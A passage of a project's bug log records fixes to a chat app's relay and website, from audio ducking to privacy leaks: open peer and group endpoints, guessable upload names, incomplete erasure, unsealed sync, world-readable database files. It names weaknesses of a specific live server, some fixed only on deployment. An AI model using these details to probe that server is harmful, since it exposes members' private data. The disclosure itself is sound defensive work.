- **Fixed** (music.md rung 4, for these two): `MusicContext::duck_db` and the score's own duck (`humanity_music::score`: down within 1 dB of its depth in 0.3 s, `DUCK_DOWN_S` 0.08 s, back within 1 dB in 1.5 s, `DUCK_UP_S` 0.5 s); the music sits 12 dB under itself (`VIDEO_DUCK_DB`) while any chat video's sound plays (`ChatVideos::sounding`: playing, with a sound track, not muted, not at zero; the app's and every wall screen's, `ScreenCore::chat_video_sounding`); the hum is not ducked. A page opened from the world (Escape, or a key; `hearing`) keeps the world's music and hum 6 dB down (`OVER_WORLD_DB`, as if through a door) until the person moves on to another page or goes back in; the app's other pages keep their rule (no music unless Settings > Music turns it on there). Not built here: music.md's low-pass "as if heard through a door", and ducking for the Media page's player and voice calls.
- **Held by**, seen red first: humanity_music `the_score_ducks_quickly_and_comes_back_slowly` (red with `duck_db` read by no one: "the duck is within 1 dB of -12 dB after 0.3 s (0.00 dB)"), `engine::music::runtime_tests::escape_keeps_the_world_heard_until_the_person_moves_on` (red against the old rule: "Escape onto the Chat page keeps the world (left: Page, right: OverWorld)") and `the_world_behind_a_page_is_6_db_down_and_a_video_ducks_the_music` (red against the old gains: "a page over the world keeps the music (left: false, right: true)").

## BUG-270: starting the score stalled the game thread (FIXED 2026-11-07, found 2026-11-07)

**Found by** the same review; measured: the frame that started the score read the music's data, chose and decoded the core set's recordings (35 Ogg files for main's three parts, 46.6 MiB as 32-bit floats), measured each against its synthesised voice and resolved the score, all on the game thread, at world entry and whenever the music came back after a page open over 30 s. Measured in an optimised build (the ignored humanity_music `decode_cost_of_starting_the_score`, 2026-11-07): the data read and resolved in 4.9 ms and main's 35 recordings decoded in 445 ms, so world entry held the game thread for about half a second (some 55 frames at 120 fps); in a debug build the same frame took 3.2 s. With BUG-266's parts the default style decodes 65 files (1016 ms optimised, 8.1 s in a debug build), which the game thread would now have waited for.
- **Fixed** (`src/engine/music.rs`): `build` runs on a worker thread (`music-build`); the frame starts it and polls it, starts the score when it is done (silence until then: the score fades in from nothing anyway), and a build finishing while a score plays takes over at the next phrase. The game thread's share of a frame: the longest step while the build ran was 0.30 to 0.63 ms in a debug build (spawning the thread, polling it, starting the score). The Dev card's Music readout shows the last build's time, the scores started and the duck.
- **Held by**, seen red first: `engine::music::runtime_tests::the_build_runs_off_the_game_thread` (the real data, the core set decoded: no frame over 25 ms or a quarter of the build; red with `start_build` running `build` inline, as the old frame did: "no frame waits for the build: the longest frame took 3229.8 ms (the build 3229.5 ms)", a debug build).

## BUG-272: the Ship hum level's hint said "compared with the music", but the hum never follows the Music Volume (FIXED 2026-11-07, found 2026-11-07)

**Found by** the same review: `hum_gain` (engine/music.rs) is Master x Ambience Volume x Ship hum level, with no Music Volume in it, while the hint read "How loud the hum is compared with the music."
- **Fixed, the words**: the hum is an ambience (rung 2: music off leaves the hum, hum off leaves the music), so the math is right and the hint now says "How loud the ship's hum is among the background sounds. It follows Ambience Volume and Master Volume, not the music's volume, so the hum stays when the music is off." (`settings.music.ship_hum_level_hint`), and `MusicSettings::ship_hum_level`'s comment says the same.
- **Held by**: `engine::music::runtime_tests::the_world_behind_a_page_is_6_db_down_and_a_video_ducks_the_music` ("the music's volume does not move the hum").

## BUG-273: Settings > Music listed only the default style until the music had played once (FIXED 2026-11-07, found 2026-11-07)

**Found by** the same review: the style list came from the music's readout, which the engine filled only after it had loaded the music's data to start a sound.
- **Fixed** (`src/engine/music.rs`): the music's data is read on the worker from the first frame, with or without an audio device and music playing or not, and again every 5 s with the reuse switch off; Settings > Music lists every style file from it (a community style dropped in included).
- **Held by**, seen red first: `engine::music::runtime_tests::every_style_is_listed_before_any_music_plays` (no device, an app page: every file of `data/music/styles` listed, the default first; red against the old frame: "every style is listed (left: [], right: [lofi, mothership_calm])").

## BUG-274: a second device-to-device file from the desktop app to the website stalled when it came straight after another between the same two people (FIXED 2026-11-07, found 2026-11-07)

**Found by** `just verify-browser-webrtc`, its first runs (the website's own file code in a real headless Chromium, the desktop app's own `FileLink`, the relay's own forwarder on loopback). A file from the browser to the desktop arrived; the next file, from the desktop to the browser, never did. The desktop's side of the first connection had closed ("ended Done, Closed"), as it does when the last channel on a connection ends (files-showcase.md, rule 2 of the first review), and nothing of that reached the browser: the app's WebRTC (str0m) sends no close, so Chromium read the connection `disconnected`, not failed, and still did a minute later, while the website kept its link in `ftLinks` with its own channel for the first file stuck "closing". Accepting the second file joined that dead link (`ftDial` then `ftJoin`): its channel read "open" (Chromium opens a channel on an SCTP association it still believes up), its first `get` (14 bytes) went nowhere, and nothing dialled again, because the website took only `failed` and `closed` as gone.
- **Red evidence** (the check, 2026-11-07): "FAIL 4. a file from the desktop to the browser: the browser saved no file in time (the desktop's link said: RelayReady, Open, TransferOpen, saved from-the-browser.bin, ended Done, Closed); the page's row is not "saved": receiving (-); the page's file connections: [{"open":true, ... "channels":[{"bytesReceived":56,"bytesSent":699488,"label":"file:970c...","state":"closing"},{"bytesReceived":0,"bytesSent":14,"label":"file:5f56...","state":"open"}],"connectionState":"disconnected", ... "pairs":["relay 127.0.0.1:56985 -> relay 127.0.0.1:55906: in-progress, 67 checks sent, 2 answered, 2 received"] ...}]".
- **Fixed** (`web/chat/chat-file-transfer.js`, cache tag v=7): a connection that was open and that the browser reads `disconnected` for `FT_DISCONNECTED_MS` (5 s) is gone (`ftLinkStateChanged`): every transfer on it waits again and the receiving ones dial afresh at once, while one back to `connected` within the wait goes on; and `ftDial` never joins a link the browser already reads as not connected. The same now covers any other silent end of the far side (its network gone), which before left a transfer waiting for minutes.
- **Not a str0m 0.25 regression**: str0m has never said a close. Desktop to desktop never met it (the app takes ICE `disconnected` as gone at once, file_link.rs), and website to website closes with a stream reset the other browser hears. The desktop's side could also wait for the browser to close its channel before it closes the connection; not done, since the website's fix covers that and any silent drop.
- **Held by**, each seen red first: `scripts/tests/file-transfer-chat-web.test.js` test 24 (red against the old file: "never happened: Ben dials afresh for the second file") and 24b (red with only the `ftDial` half: "the wait"), and `just verify-browser-webrtc`, whose shape 4 runs straight after shape 3 (the run above was red; green after the fix).

## BUG-275: a Files upload the server could not clean at the finish showed the server's words, where the chat asks "Send it anyway, or don't send?" (FIXED 2026-11-07, found 2026-11-07)

**Found by** BUG-264's own "Not in this fix" line. Since BUG-260 the relay refuses with 422 (`CANNOT_CLEAN`: `PICTURE_UNREADABLE`, `VIDEO_UNREADABLE`, `HEIF_REFUSED`) a file whose hidden details it could not remove, and stores nothing (a resumable upload's session is dropped). The chat asks the person there; the Files routes showed the server's words with Close.
- **Which routes could meet it**: on the website, Add to Files and an item's Edit (the resumable upload's finish, `web/pages/files-upload.js`) and Shared Files (the single `/api/upload?share=1`). The usual case is a HEIC or AVIF photo: the website cannot clean HEIF, so `upload-clean.js` `decide` sends one to a public place as picked for the server to clean, and the server refuses one it cannot read through. Beyond that, any file whose verdict differs between the page and the server (a page loaded before a server update). On the desktop, the same three routes (Add to Files and an item's Edit through `files/resumable.rs`, Shared Files through `files/shared_upload_step.rs`); the desktop cleans with the relay's own strips, so its verdict matches the server's and a 422 comes only from a disagreement (an app and a server of different versions). All six now ask.
- **Fixed, the chat's own pieces and words** (`upload_keep.*`, no new words): the question in its own window, "Don't send" first and holding the focus, "Send anyway" second, each with its hint. "Don't send" ends it, nothing stored, the row gone, the page saying so; "Send anyway" uploads the file **exactly as picked** (never the cleaned copy: a photo this app cleaned and the server still refused goes again whole) with `keep_metadata` and the person's signed choice, to the same place (published, or added to its item). Any other refusal keeps its words; a 422 for an upload already kept by choice (which the server never cleans) is only words. Web: `files-upload.js` (a 422 fails with `cannotClean`), `files-add.js` (`runUpload` split from `startUpload`, `askAfterServer` with `upload-clean.js` `askSendAnyway`, `asPicked` in `sendingOf`, the row offering nothing while the window is open), `shared-files-upload.js` (`send`'s `picked`); cache tags files-upload v=6, files-add v=6, shared-files-upload v=5. Desktop: `resumable.rs` `Event::CannotClean { words }` (in place of `Event::Failed`), `uploading.rs` (the row goes and `keep_ask` holds the record `as_picked`, from its `origin`), `shared_upload_step.rs` (the 422 marked `CANNOT_CLEAN_TAG` as the chat's is; `shared_sent`), `shared_files.rs` (`shared_ask`, the window, the queue waiting for the answer), and one window for every such question, `chat/attach_step.rs` `keep_ask_window` (the chat's `draw_server_ask` and the Files page's `draw_keep_ask` now draw it too).
- **The protected setup is not asked**: its promise is that a file goes only with its location removed (docs/design/files-showcase.md: under it a file that could not be checked is sent nowhere), so under it every route keeps the server's words. The chat did not keep that promise at its own 422: BUG-276.
- **Held by**, each seen red first: web `scripts/tests/files-web-files.test.js` 6 (Add to Files: a HEIC refused at the finish, Don't send and Send anyway, a cleaned photo going again as picked, the protected setup and another refusal keeping their words; red against HEAD's web/: "a HEIC refused at the finish: the question opens", actual null, the row saying the server's words with Close), `drop-files-web.test.js` 3c (an item's Edit; red: "dont-send: the question opens", actual null) and 7c (Shared Files; red: "a HEIC refused: the question opens", actual null, the status "Not uploaded: HEIC and AVIF photos cannot be cleaned..."); desktop `gui::pages::files::keep_ask_tests::the_servers_422_at_the_finish_is_asked_about` (Add to Files and an item's Edit through the simulated server's new `Trick::CannotClean`; red against the worker and page from before: "Add to Files: the page asks (it said \"garden.jpg: This picture could not be read all the way through, ...\")") and `shared_files_asks_at_the_servers_422` (the Shared Files place drawn whole against a loopback server answering 422; red: "dont-send: the question opens (the place said \"This picture could not be read all the way through, ...\")").

## BUG-276: the chat asked "Send anyway?" after the server's 422 under the protected setup (FIXED 2026-11-07, found 2026-11-07)

**Found by** BUG-275's work, on both apps. The protected setup promises that a file goes only with its location removed, and the chat's attach step keeps it (a file that could not be checked is sent nowhere), but the question after the server's 422 (BUG-260) was asked whatever the setup said. A HEIC photo goes to a room as picked for the server to clean even under the protected setup (`upload-clean.js` `decide`), so an unreadable one met "Send anyway", which stored it with its details.
- **Fixed**: under the protected setup the server's 422 is said in the server's words, as any other refusal is, and nothing waits to be sent. Web `web/chat/chat-messages.js` `uploadPrepared` (`attachProtectedOn()`, cache tag v=29); desktop `chat/attach_send.rs` `drain` (`engine::protected::is_on`).
- **Held by**, each seen red first: `scripts/tests/upload-keep-web.test.js` 4 (red against HEAD's chat-messages.js: "no question under the protected setup", actual 1 window) and `gui::pages::chat::attach_send::keep_tests::the_servers_422_under_the_protected_setup_says_its_words` (red against `drain` from before: "nothing asked under the protected setup").

## BUG-277: a missing page on the website showed nginx's own page, naming its version (FIXED 2026-11-07, live on united-humanity.us the same day; found 2026-11-07)

**Found by** the website checklist, checked live with curl on 2026-11-07: `https://united-humanity.us/<anything missing>` answered "404 Not Found" over "nginx/1.22.1", with no way on, and the `Server:` header named the version too, which tells anyone scanning for a known flaw exactly which to try. `scripts/nginx/humanity.conf` had no `error_page` and no `server_tokens`.
- **Fixed in the repo** (2026-11-07): `web/pages/404.html`, our own page in plain words with a way on (the front door, the Library, How-to, Chat, report the link); `humanity.conf` sends a missing address there (`error_page 404 /404.html;`, the page `internal`) and has `server_tokens off;` in every server block. The relay's own 404s (`/api/`, `/uploads/`) pass through as before. `scripts/provision-vps.sh` also declares the `resumable_limit` zone the config uses, which a freshly provisioned server lacked.
- **Held by** `scripts/tests/not-found-web.test.js` (red against the old config: no error_page, all four server blocks without server_tokens; and with the page missing).
- **Why a push does not fix the live site**: the deploy (`.github/workflows/deploy.yml`) copies the page into the web root (`scripts/sync-web-root.sh`) but never touches nginx, and `provision-vps.sh` installs `humanity.conf` only when a server is first set up. On united-humanity.us `/etc/nginx/sites-enabled/humanity` is a plain, hand-edited file (not the usual link), drifted from the repo, so it must not be overwritten with the repo's copy.
- **Applied live** (2026-11-07, after the deploy put `/var/www/humanity/404.html` in place): both files backed up to `/root/humanity.nginx.2026-11-07.bak` and `/root/nginx.conf.2026-11-07.bak`; Debian's commented `server_tokens off;` turned on in `/etc/nginx/nginx.conf` (http level, so every site on the box, the Forgejo one included; the per-block lines in the repo copy are then redundant on this server and were not added); `error_page 404 /404.html;` and `location = /404.html { internal; }` added after the one `    index index.html;` line, inside the united-humanity.us 443 block; `nginx -t` passed and nginx reloaded. Checked from outside: a missing page answers 404 with "This page is not here" and `Server: nginx` with no number; `/`, `/chat/`, `/privacy` and git.united-humanity.us answer as before, and `/api/<missing>` is still the relay's own answer. Undo: copy the two `.bak` files back and reload.

## BUG-278: the public list of who is online names people who turned off "Show others when I am online" (FIXED 2026-11-07, found 2026-11-07)

**Found by** the privacy-notice inventory (2026-11-07, read from the code). `GET /api/peers` (`src/relay/api.rs` `get_peers`, about line 1294) needs no sign-in and lists every connected key and display name with `status: "online"`, with no check of the person's hide-presence choice, while the roster sent over the socket does mask them (`src/relay/broadcast.rs:256-266`), and the Library's "How Your Privacy Is Built" and `docs/reference/retention_and_deletion_semantics.md` say a hidden person's presence never leaves the server. A first sign-in also broadcasts `MemberJoined` with key and name (`src/relay/handlers/sign_ups.rs:111-117`).
- **Confirmed** in the code on 2026-11-07, and one more leak of the same kind found beside it: `broadcast_peer_list` (`src/relay/handlers/broadcast.rs`, sent to every socket after a `/verify`, a moderation command or a status change) listed every connected key, hidden or not, while the list a socket gets at sign-in (`live_conns.rs` `peer_list_for`) leaves hidden people out. Every new member starts hidden (`members.rs` `join_server_on`), so the `MemberJoined` sent at a first sign-in always named someone hidden. (Neither app acts on `member_joined`: the website ignores it and the desktop app only logs it.)
- **Fixed**: `GET /api/peers` (`src/relay/api.rs` `get_peers`) leaves presence-hidden people out; the route stays, since `docs/admin/SELF-HOSTING.md` lists it among the always-served ones. `join_as_member` (`handlers/sign_ups.rs`) sends `MemberJoined` only for someone who shows their presence; the hidden newcomer still appears in the full user list, masked offline. The broadcast peer list names its hidden people in a field that is never serialised (`RelayMessage::PeerList.hidden_keys`, `#[serde(skip)]`), and the send loop (`relay.rs`, through `live_conns.rs` `for_socket`) takes them out of every socket's copy but their own, so a hidden person's own app still gets its role and status from it.
- **Held by** `src/relay/handlers/presence_hidden_tests.rs` (three tests, each red against the code before its fix: `/api/peers` listed the hidden key; the first sign-in put `MemberJoined` on the bus; with `for_socket` passing the list unchanged, the visible member's copy named the hidden one).

## BUG-279: erasing an account leaves some of the person's data on the server, and the export leaves some out (FIXED 2026-11-07, found 2026-11-07)

**Found by** the privacy-notice inventory (2026-11-07). `delete_account` (`src/relay/storage/account.rs:295-390`) does not remove: copies in `pinned_messages` (the retention sweep skips pins too), `task_comments`, `user_data` (the website's settings sync, never deleted at all), `system_profiles`, `signed_objects` and the P2P group tables and `votes`, `bug_reports` and `bug_votes`, `reputation` and its events, trades, guilds, streams and stream chat, assets, projects and skills, `link_codes`, `invite_codes` and legacy `peers` rows. `user_data` and `system_profiles` are also missing from the export. The Library's "How Your Privacy Is Built" says an erase removes "all of its data", and `erased_accounts.rs` that it "removes everything". Bans and reports about the person stay on purpose (`account.rs:181-187`) and are not part of this bug.
- **Confirmed** table by table on 2026-11-07, plus a few the entry did not name: `trust_scores`, `ai_status`, `issuer_trust` and `vc_index` (keyed by the person's DID), `seller_ratings`, `key_rotations`, and the `created_by` of rooms and voice rooms. The desktop app's erase dialog also said "Reputation history stays", as a sanction; nothing reads reputation but its public leaderboard, so it constrains nobody.
- **Fixed** (`src/relay/storage/account.rs`): erased, and exported first (the lint `account_sql_lint` holds the two together): the settings sync and the computer details (both newly in the export), pinned copies of their messages, task comments, every signed object they authored except proposals and votes, their place and their messages in other people's P2P groups, a P2P group or guild they started (closed, with its members' places, invites, epochs and messages: only a group's starter can admit, remove or re-key it), votes on decisions still open (with their objects), their credentials, trust score, AI status and issuer trust, reputation and its events, bug votes (each report's count goes down with them), trades and market orders, streams and their chat, stream chat under their name, assets, skills and verifications, link and invite codes, seller rating, legacy `peers` rows and key rotations. Kept for other people with their key and name taken out: a pin they made of someone else's message, the bug reports they sent (with the browser and page too), events they caused in someone else's reputation, the other side of a finished trade, an invite of someone else's they used, a project and a room they made. Kept on purpose, and said: bans, mutes and reports about them (as before), votes on decisions already closed and the proposals they made (a decided result rests on them). `erase_left_rows` reads every new table (its pinning test now knows the fingerprint bind; `signed_objects` joins `signed_profiles` among the tables it does not read, because linked servers gossip copies back). Linked servers are asked to remove messages and the profile, as before; the copies of signed objects they hold stay there, which the dialog says.
- **Both erase dialogs** say what stays and why in one text by key (`privacy.erase_what_stays`): the desktop app's Settings replaces its old paragraph, the website's confirmation adds it.
- **Held by** `src/relay/storage/account_left_behind_tests.rs` (every table above seeded for two people, one erased; red against HEAD's `account.rs`: "the export holds settings_sync: null", and with the export assertions taken out, "still holds Ann's row: ... user_data", the first table the old erase never touched).

## BUG-280: bug reports, with the reporter's browser name and window size, are public (FIXED 2026-11-07, found 2026-11-07)

**Found by** the privacy-notice inventory (2026-11-07). The website's bug form captures the browser's user agent, window size and page address (`web/pages/bugs-app.js:64-68`), and `GET /api/bugs` returns every report with `reporter_key`, `reporter_name`, `browser_info` and `page_url` to anyone, signed in or not (`src/relay/api.rs` `bug_to_json`, about line 3558). `docs/admin/SELF-HOSTING.md` says the relay "Does NOT track users".
- **Confirmed** on 2026-11-07, both apps: the website sends the full user agent and window size, the page address, the key and the name; the desktop app sends its version and system ("HumanityOS native v... (windows)"), `native/bugs`, the key and the name. Neither app showed the browser details anywhere; both showed the name ("by X").
- **Fixed, with the safe default** (the operator's call is asked in the hand-back: whether the reporter's NAME should be public again): `GET /api/bugs` gives what was reported and nothing about who sent it or from where (no `reporter_key`, `reporter_name`, `browser_info` or `page_url`; `src/relay/api.rs` `bug_to_json`). The admins and moderators read those with `POST /api/bugs/details`, signed over `bug_details` (a POST because a Dilithium3 key and signature in an address would pass nginx's 8 KB request-line limit; 401 for a bad signature, 403 for anyone else). Both apps have a "Show who sent each report" button for them (the website's signs through `getPqSignedAuth`, as a vote does; the desktop's through `pq_sign_chat`), and a refusal says why in words and goes back to the list everyone gets. Both forms now say what is sent and who sees it (`bugs.auto_captured` rewritten on the website, `bugs.who_sees` on the desktop).
- **Left as it was, and worth a look**: filing a report is unauthenticated (`create_bug` takes `reporter_key` and `reporter_name` as the client says), so a report can name anyone; with names no longer public, only the admins could be misled by one.
- **Held by** `src/relay/bug_reports_tests.rs` (red against the old behaviour, everything to everyone: the anonymous list carried the key, the name, the browser and the page; the staff read is new, with a member's signed read refused 403 and another person's signature 401).

## BUG-281: every website page asks GitHub for the newest version, so GitHub sees every visitor (FIXED 2026-11-07, found 2026-11-07)

**Found by** the privacy-notice inventory (2026-11-07). The update checker in `web/shared/shell.js` (about line 2153) fetches `https://api.github.com/repos/Shaostoul/Humanity/releases/latest` three seconds after every page loads (at most once per 30 minutes per browser), on every page that loads the shell; `download.html` calls it on load too. GitHub sees each visitor's IP address and browser. A comment in `src/relay/front_door.rs:7-10` (the route behind the front door's update cards) says visitors talk only to this server, never to GitHub's API, and the devlog already stopped asking GitHub (2026-11-02).
- **Confirmed** on 2026-11-07: three files asked `api.github.com`: `web/shared/shell.js` (every page), `web/pages/download.html` (three times: the installer link, the desktop's update check and the version badge) and `web/pages/dev-claude.js` (the Dev workbench's Claude tab: the newest release, the newest commit on main and `docs/PRIORITIES.md`). The site's Content-Security-Policy allowed it (`scripts/nginx/humanity.conf`, all three server blocks), and so did the relay's own policy for a Files item's page (`files_page.rs` `SHELL_VERSION_CHECK`, added 2026-10-12 because the shell's check was refused there).
- **Fixed**: each reads this server instead. The newest version, its files and their sizes come from `/releases/manifest.json`, which the server already writes when a release lands (`scripts/vps/regen-releases-manifest`, after `mirror-to-vps`; live on 2026-11-07, newest `v0.1549.0`). `/api/releases` was not used: it carries the announcement's version and headline but no files or sizes, which the download page needs. The download buttons link the release file's own address on GitHub Releases (`releaseFileUrl`), so GitHub sees a visitor only when they press one, and the page still says the download comes from GitHub Releases. The Claude tab reads `/dev-info/main.json` (the commit's time and subject) and `/dev-info/priorities.md`, written by every deploy from the checkout it has just set to main (`scripts/sync-web-root.sh`, outside the website's `data/`, which holds only tracked JSON); its words say "as of the website's last update" (`dev_claude.web_release_hint`, `web_main`, `web_tier0_hint`, `web_no_release`). `api.github.com` is gone from the repo's nginx policy and from the Files page's own (`page_csp`, `with_connect_source` removed). A server without a release list shows no update mark rather than asking anyone else.
- **Not changed**: the desktop app's own update check (`src/updater.rs`, hourly, user agent `HumanityOS-Updater`, no identity), which downloads its updates from GitHub Releases and is named in the privacy policy's desktop section, and its Dev > Claude (`src/gui/pages/dev_agents/read.rs`), a developer's tool on their own computer.
- **The live nginx** still lists `https://api.github.com` in `connect-src` three times (checked read-only 2026-11-07); harmless now that no page asks it. To match the repo (optional): `ssh humanity-vps`, then `cp /etc/nginx/sites-enabled/humanity /root/humanity.nginx.bug281.bak && sed -i 's| https://api.github.com||g' /etc/nginx/sites-enabled/humanity && nginx -t && systemctl reload nginx` (if `nginx -t` fails: `cp /root/humanity.nginx.bug281.bak /etc/nginx/sites-enabled/humanity`). Check: `grep -c api.github.com /etc/nginx/sites-enabled/humanity` prints 0.
- **Held by** `scripts/tests/no-github-web.test.js` (red against the tree before the fix: the three files asked `api.github.com`, the policy allowed it, and the deploy wrote no `/dev-info/`; it also runs the download page's own helpers on a sample list, and the deploy's lines under bash with a commit subject full of quotes and backslashes) and `files_page_tests.rs` `the_page_keeps_blob_pictures_in_its_csp` (the Files page's `connect-src` is the relay's alone).

## BUG-282: a file attached in a members-only room can be opened by anyone who has its link (FIXED 2026-11-08, found 2026-11-07)

**Found by** the privacy-notice inventory (2026-11-07). The relay serves `data/uploads` with no access check (`src/relay/mod.rs:1488`, `nest_service("/uploads", ServeDir::new("data/uploads"))`; nginx proxies `/uploads/` to it), so an attachment posted in a members-only room is readable by anyone given or guessing its address, and the stored name is the upload time in milliseconds plus the original file name, with no random part (`src/relay/upload_rules.rs:267-277`). Members-only Files items are checked (`files_counts.rs:23-31`); chat attachments are not.
- **Confirmed** on 2026-11-07: `/uploads` was a bare `ServeDir`, and the stored name `<ms>_<stem>.<ext>` (the same twice in one millisecond, and guessable from the time and the file name).
- **Fixed**:
  - Every stored name carries 128 random bits (`upload_rules.rs` `stored_name`: `<ms>_<32 hex>_<stem>.<ext>`); both apps drop them from the name they show (`fileCardName`, `shown_name`).
  - A file is bound to the chat room its owner posts it in (`user_uploads.room`, ALTER-added for older databases; `src/relay/upload_rooms.rs` `note_posted`, called when a chat line is kept): the first room, or a room that reads at Anyone whenever it is posted in one. Only the poster's own file is bound, so linking someone else's address binds nothing. A file never posted in a room (a Files item, a sealed private file) has none and is served as before.
  - A gate in front of `/uploads` (`upload_rooms.rs` `gate`) serves a file bound to a room that does not read at Anyone NOW only to someone who may read that room (`chat_access::may_see`, so a ban, or a room closed to them, ends it at once; a room opened to Anyone makes its files public), proven by the session's upload token in `X-Upload-Token` (the desktop app, whose every file read now carries it for that server's `/uploads/`: `src/net/upload_auth.rs`, used by the picture loader, the file card, the video player and the 3D view) or by a room ticket in the address, `?t=` (the website, whose pictures, players and Download links cannot send a header: `POST /api/uploads/room-ticket` with the upload token in the header, one per room, an hour long, stateless under a key drawn at each start, holding a fingerprint of the person and no key; `web/chat/app.js` adds it to every `/uploads/` address the room's messages show, through one watcher on the message lists). A video's poster picture follows its video. Anything else is refused in words (401).
- **Held by** `src/relay/upload_rooms_tests.rs` (through the relay's own router on 127.0.0.1: a stranger 401, a reader with the token or the room's ticket 200, another room's or an old ticket 401, a banned holder 401, the room opened to Anyone 200; red against the old code: two names for one file matched in one millisecond, and the stranger got 200), `src/net/upload_auth.rs`'s test (the token goes to that server's `/uploads/` alone, never another server, route or plain http) and `scripts/tests/room-files-web.test.js` (the ticket added once, to this server's files alone; the shown name; red against the old page).

## BUG-283: the website's settings sync sends notes and settings unsealed when it has no key (FIXED 2026-11-07, found 2026-11-07)

**Found by** the privacy-notice inventory (2026-11-07). `encryptSyncData` in `web/chat/app.js` (about line 638) returns the plain text when `deriveSyncKey()` has no key, and again when encryption throws ("Sync encryption failed, sending plaintext"), so notes, to-dos, the garden and settings can reach the server's `user_data` readable by its operator. `docs/design/unpairable-dms.md` calls the sync "Encrypted storage".
- **Confirmed** in the code on 2026-11-07, with a second half: `decryptSyncData` applied anything from the server that was not a sealed copy (and anything that failed to open) as if it were this browser's own, so an unsealed copy, or one a server wrote, became the page's settings. `identitySeed()` (`web/chat/crypto.js`) is null for an identity whose key this browser cannot read back, which is when the sync had no key. The desktop app has no settings sync (it neither sends `sync_save` nor reads `__sync_data__`), so this is the website's alone.
- **Fixed**: `encryptSyncData` returns null with no key and when sealing fails, and `scheduleSyncSave` then sends nothing and says why once a page load, in a yellow notice ("Your notes and settings were not copied to the server. This browser could not seal them with your key, and they are never sent unsealed. They are still here on this device.", `chat.sync_not_sealed`). `decryptSyncData` opens only a version-1 sealed copy; anything else returns null, which keeps this device's copy, and the next save replaces the server's with a sealed one (so an unsealed copy left from before is overwritten, with no conversion code). The relay keeps only a sealed copy too (`handlers/msg_handlers.rs` `is_sealed_sync_blob`: `{v: 1, iv, encrypted}`, a 12-byte nonce and at least the 16-byte tag), and answers an older page still open somewhere in words instead of `sync_ack`.
- **Held by** `scripts/tests/sync-sealed-web.test.js` (the page's own sync code under Node's WebCrypto; red against the code before: with no key, and after a failed seal, the note went out as plain text, and an unsealed server copy was applied) and `src/relay/handlers/msg_handlers_sync_tests.rs` (red before: the relay stored an unsealed copy).

## BUG-284: a P2P group's name, member list and who posted when are served to anyone (FIXED 2026-11-08, found 2026-11-07)

**Found by** the privacy-notice inventory (2026-11-07). BUG-261 is that the server can read these; this is worse: `GET /api/v2/objects` (`src/relay/api_v2_objects.rs` `list_objects`) needs no sign-in and returns the signed objects, group creation and membership included, to anyone, and the objects are copied to linked servers. The messages themselves stay sealed. `docs/reference/retention_and_deletion_semantics.md` describes groups as "opaque ciphertext plus signed membership objects".
- **Confirmed**, and wider than the entry said: `/api/v2/groups` was not a signed request at all (`GET ?pubkey=<hex>`, and keys are public, so anyone could list anyone's groups with their names and members), and `GET /api/v2/objects/{id}`, `/api/v2/groups/{id}/members`, `/messages`, `/epoch` and `/epochs` each served a group's rows to anyone who had its id. `GET /api/v2/objects?author_fp=` listed a person's group objects too, and `/count?object_type=group_v1` said how many groups the server carries.
- **Fixed** (`src/relay/api_v2_objects.rs`): the object list never carries a group's objects (`is_group_object`: every `group_*` type), whatever it is asked for; `GET /api/v2/objects/{id}` refuses a group's object (401, in words); `/count` refuses a group type. A member reads with a signed POST, `{key, timestamp, sig}` over `p2p_group_read\n<time>` (fresh for five minutes; a POST because a Dilithium3 key and signature in an address would pass nginx's 8 KB request-line limit): `POST /api/v2/groups` (this person's own groups), `POST /api/v2/groups/{id}/members|messages|epoch|epochs` and `POST /api/v2/objects/{id}`, each answered only for an active member of that group (403 otherwise, the same whether or not the group exists here). The GET routes for the group projection are gone (no compatibility before v1.0). Both apps sign every group read: the website through one helper (`web/chat/chat-groups-p2p.js` `groupRead`, `pqSignChatMessage`), the desktop app through `src/net/api_v2.rs` `group_read` (`pq_sign_chat`), with the seed passed to every group read (`group_remove::Http`, `engine/group_report.rs`, `chat/p2p_groups.rs`). Linked servers that receive the group objects by gossip serve them through the same code once they run this release.
- **What remains of BUG-261**: the server that carries a group, and every linked server its objects are gossiped to, can still READ the group's name (the `group_v1` payload), its members (the roster and the `group_member_v1`/`group_join_v1` objects, by key), the fingerprints each epoch key is sealed to, and each message's author fingerprint and time; and anyone with a copy of such a server's database can too. What is said stays sealed. The certificate design in BUG-261 (the name sealed under the epoch key, membership held by the members, the author inside the sealed part, times coarsened, messages padded) is still the fix for that, and is still planned as its own piece of work.
- **Held by** `src/relay/group_reads_tests.rs` (a stranger's list, lookups and signed reads carry nothing of a group; a member reads it all signed; a stale signature is refused; red against the old list and lookup: the stranger's list held `group_v1` and `group_msg_v1`) and `scripts/tests/group-report-web.test.js`, whose stand-in server now refuses an unsigned or GET group read as the relay does (red against the website's old unsigned reads: 17 of its 24 tests failed).

## BUG-285: the live relay database is readable by every account on the server (FIXED in the repo 2026-11-07, reaches both servers by itself; found 2026-11-07)

**Found by** the privacy-notice inventory, checked read-only on united-humanity.us 2026-11-07: `/opt/Humanity/data/relay.db` is mode 644 (`humanity:humanity`) in a 755 folder, so any account on the box (www-data for nginx, the Forgejo service, any other) can read every member's profile, room messages, push addresses, reports and the rest; `data/backup.key` is 600, as it should be. Nothing sets a umask: the relay's unit written by `scripts/provision-vps.sh` (around line 248) has no `UMask=`, so SQLite creates its files with the default 644. Defence in depth, not a known leak: nginx does not serve `/opt`.
- **Confirmed** read-only on both servers on 2026-11-07, with more than the entry said: on united-humanity.us `relay.db`, `-wal` and `-shm` are 644, and so is `data/vapid_private.key` (the Web Push signing key, made on 2026-08-12, before keys were written private), the relay's own sealed 6-hourly backups in `data/backups/` (644 in a 755 folder) and `backup-host.json`; public.guide is the same (`relay.db*` and `vapid_private.key` 644). `backup.key`, `erased-accounts.key` and `backup-destination.secrets.json` were already 600. Who else reads these: nobody but root. nginx proxies `/uploads/` to the relay and serves only `/var/www` (`/etc/nginx/sites-enabled/humanity`); the backup timer, the disk guard, the watchdog and the follower have no `User=` (root); the deploy and the operator's backup pull (`scripts/backup-relay-from-vps.ps1`) log in as root (`whoami` on both: root).
- **Fixed in the repo**, so that a deploy or the follower fixes each server with no hand step:
  - The relay tightens at every start, right after the database opens (`src/relay/owner_only.rs`, called from `run_relay`): the database and its `-wal`, `-shm` and `-journal`, every `*.key`, `*.secrets.json`, `backup-host.json` and the claim code beside it to 0600, and the folders of private copies (`backups`, `backup-stream`, `backup-host`, `media-members`, `uploads-resume`, `media-waiting`, and `<repo>/backups`) to 0700 with their files 0600. SQLite gives a log or shared-memory file it makes later the database file's mode. Not touched: the database's own folder (the checkout's `data/`, which also holds the game data) and the public uploads. Only what has the database file's owner is changed: the deploy's copies of the program in `<repo>/backups` (root's) are passed over.
